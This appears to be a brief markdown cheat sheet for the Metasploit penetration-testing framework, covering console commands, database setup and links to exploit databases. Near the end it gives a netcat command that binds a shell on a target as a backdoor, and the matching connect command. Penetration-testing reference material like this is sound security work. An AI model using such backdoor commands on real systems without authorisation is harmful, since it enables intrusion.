
### Overview
A framework to find and exploit vulnerabilities on a system.

### Examples
`db_nmap`  
nmap scan that adds output to the database.  
`workspace -a new`  
Adds a workspace named "new"  
`services`  
Displays services found on hosts  
`hosts`  
Lists hosts  
`search mysql type:auxiliary`  
Shows auxiliary modules concerning mySQL  
`info`  
Shows info about the module  
`set rhosts`  
Sets the target IP of a module  
`search cve:3880`  
Search for a specific Common Vulnerabilities and Exposures number  
`set payload`  
Shows payloads that can be set  
  


### Important Flags

  
### Tips  
Initialize the framework and console via:  
`sudo service postgresql start`  
`sudo msfdb init`  
`msfconsole`  
  
Use the `-sV` flag for nmap scans  
  
[https://www.cvedetails.com/](https://www.cvedetails.com/) contains a bunch of info about exploits, which can be filtered for Metasploit modules  
[https://www.rapid7.com/db/?type=metasploit](https://www.rapid7.com/db/?type=metasploit) Database of metasploit modules.  

`nc -l -p [port] -e /bin/bash`  
in order to open a backdoor on the target  
`nc [targetIP] [targetPort]`  
in order to connect to the target  
  
### Screenshots
![]()